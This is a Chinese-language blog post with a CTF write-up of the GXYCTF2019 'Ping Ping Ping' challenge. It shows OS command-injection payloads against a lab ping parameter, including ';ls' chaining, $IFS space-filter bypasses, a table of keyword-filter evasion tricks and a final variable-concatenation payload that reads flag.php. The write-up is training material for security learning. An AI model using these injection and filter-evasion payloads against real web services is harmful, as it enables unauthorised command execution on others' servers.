+++
title = '[GXYCTF2019]Ping Ping Ping 命令注入'
date = 2026-12-24T13:20:00+08:00
draft = false
categories = ['学习笔记', 'CTFwriteup']
summary = 'GXYCTF2019 的一道命令注入题：打开靶场只有一个 /?ip=，在 Burp 里把 ip 参数改成 127.0.0.1 就能 ping 通，用 %3b 拼上 ls 看到 flag.php。空格被过滤就用 $IFS$9 绕过，flag 关键字又被过滤，引号和反斜杠都不行，最后用变量拼接 b=ag;cat$IFS$1fl$b.php 读出 flag。'
showToc = true
+++

这是一道 OS 命令注入题：页面没有输入框，只有一个查询参数，后面依次遇到空格过滤和关键字过滤，靠 `$IFS` 和变量拼接绕过。

## 页面只有一个 `/?ip=`

打开靶场，页面没有输入框，只有左上角一行 `/?ip=`：

![靶场页面：没有输入框，只有 /?ip=](/images/posts/gxyctf2019-ping-ping-ping/01-ip-param-empty.png)

`/?ip=` 是查询字符串的格式（`?ip=xxx`），页面没地方填，说明参数得自己改数据包传进去。打开 Burp Suite 抓包，把请求行改成：

```http
GET /?ip=127.0.0.1 HTTP/1.1
```

响应里 `Server` 是 `openresty`、`X-Powered-By` 是 `PHP/5.6.40`，`<pre>` 里回显了 ping 的结果：

```text
PING 127.0.0.1 (127.0.0.1): 56 data bytes
```

![Burp 请求 /?ip=127.0.0.1，响应回显 PING 127.0.0.1 的结果](/images/posts/gxyctf2019-ping-ping-ping/02-burp-ping-127.png)

能 ping 通，说明后端确实把 `ip` 参数拼进了系统命令里执行，接下来试命令注入。

## 用 `%3b` 拼接命令

在 shell 里，`;` 用来把两条命令接在一起顺序执行。把参数改成 `127.0.0.1;ls`，放在 URL 里时 `;` 要写成 `%3b`：

```http
GET /?ip=127.0.0.1%3bls HTTP/1.1
```

回显在 ping 结果之后多出了两行：

```text
flag.php
index.php
```

![Burp 请求 /?ip=127.0.0.1%3bls，回显列出 flag.php 和 index.php](/images/posts/gxyctf2019-ping-ping-ping/03-burp-semicolon-ls.png)

分号没有被过滤，命令注入成功，当前目录下有 `flag.php` 和 `index.php`，flag 就在 `flag.php` 里。

## 空格被过滤：用 `$IFS` 代替空格

直接 `cat flag.php`：

```http
GET /?ip=127.0.0.1%3bcat%20flag.php HTTP/1.1
```

这次没有回显文件内容，而是返回了一句 `fxxk your space!`：

![Burp 请求 /?ip=127.0.0.1%3bcat%20flag.php，响应 fxxk your space!](/images/posts/gxyctf2019-ping-ping-ping/04-burp-space-filtered.png)

`cat` 和 `flag.php` 之间必须有空格，所以是空格被过滤了。shell 里 `$IFS` 是内部字段分隔符（默认包含空格、Tab、换行），可以拿它顶替空格；为了让后面的 `flag.php` 不被当成变量名的一部分，后面再接一个空变量（`$9`、`$1` 都可以）把变量名断开，也可以写成 `${IFS}`：

```bash
cat$IFS$9flag.php
```

> `${IFS}` 这种带花括号的写法更直观，但部分题目连花括号 `{}` 也会过滤，`$IFS$9` 不依赖花括号。

换成下面的请求：

```http
GET /?ip=127.0.0.1%3bcat%24IFS%249flag.php HTTP/1.1
```

回显变成了：

```text
fxxk your flag!
```

![Burp 请求 /?ip=127.0.0.1%3bcat%24IFS%249flag.php，响应 fxxk your flag!](/images/posts/gxyctf2019-ping-ping-ping/05-burp-ifs-bypass-flag-filtered.png)

空格这一关过了，但 `flag` 这个字符串又被过滤了。

## `flag` 关键字被过滤的常见绕过

输入里只要出现完整的 `flag` 就会触发过滤，那就要让请求里不出现 `flag`，但 shell 执行时还能还原成 `flag.php`。常见的几种绕过方式：

![flag 关键字过滤绕过对比表：引号、反斜杠、变量展开、glob、命令替换](/images/posts/gxyctf2019-ping-ping-ping/06-flag-filter-bypass-table.png)

| 写法 | 展开结果 | 需要的存活字符 |
| --- | --- | --- |
| `fl""ag.php` / `fl''ag.php` | `flag.php`（引号被去掉） | `"` 或 `'` |
| `fl\ag.php` | `flag.php`（反斜杠转义普通字符后被移除） | `\` |
| `b=ag;fl$b.php` | `flag.php`（变量展开） | `$`、`;` |
| `fl?g.php` / `fl*.php` | 由 glob 匹配真实文件名 | `?` 或 `*` |
| `` `echo ZmxhZg== \| base64 -d` `` | `flag`（命令替换） | 反引号 / `$()` |

不过在本题里，在 `flag` 中间加引号（`fl""ag.php`）行不通，加反斜杠（`fl\ag.php`）也不行——大概率是引号和反斜杠也被一起过滤了。那就试第三种：变量拼接。

## 变量拼接拿 flag

思路是把 `flag` 拆成两段：先定义变量 `b=ag`，再把剩下的写成 `fl$b.php`。shell 展开时把 `$b` 换成 `ag`，拼起来正好是 `flag.php`；而请求里出现的是 `fl$b.php`，不含 `flag` 子串。

完整的 payload：

```bash
b=ag;cat$IFS$1fl$b.php
```

URL 编码之后发出去：

```http
GET /?ip=127.0.0.1%3bb%3dag%3bcat%24IFS%241fl%24b.php HTTP/1.1
```

- `b=ag` 和后面的 `cat` 之间用 `;` 隔开；
- `cat` 和文件名之间的空格照旧用 `$IFS$1` 代替；
- `fl$b.php` 里的变量名到 `.` 就结束了，`$b` 展开成 `ag`，`.php` 原样保留，合起来就是 `flag.php`。

这次页面终于把文件内容回显了出来：

```php
PING 127.0.0.1 (127.0.0.1): 56 data bytes
<?php
$flag = "CTF{df0e89d3-5dca-44ef-9300-17055ca86ddf}";
?>
```

![Burp 请求 /?ip=127.0.0.1%3bb%3dag%3bcat%24IFS%241fl%24b.php，回显 flag.php 内容](/images/posts/gxyctf2019-ping-ping-ping/07-burp-variable-bypass-flag.png)

拿到 flag：

```text
CTF{df0e89d3-5dca-44ef-9300-17055ca86ddf}
```

## 小结

- 页面只有一个 `/?ip=`、没有输入框时，多半是 GET 查询参数，抓包改请求即可；`;`、空格这类字符放在 URL 里要编码（`;` → `%3b`，空格 → `%20`）；
- 参数被直接拼进 shell 命令时，用 `;` 连接命令，先 `ls` 看看目录里有什么文件；
- 空格被过滤：用 `$IFS$9`、`$IFS$1` 或 `${IFS}` 代替空格；
- `flag` 等关键字被过滤：可以尝试引号拆分、反斜杠转义、变量拼接、glob 通配、命令替换；本题前两种不行，变量拼接 `b=ag;cat$IFS$1fl$b.php` 成功；
- 最终 payload：`127.0.0.1;b=ag;cat$IFS$1fl$b.php`。
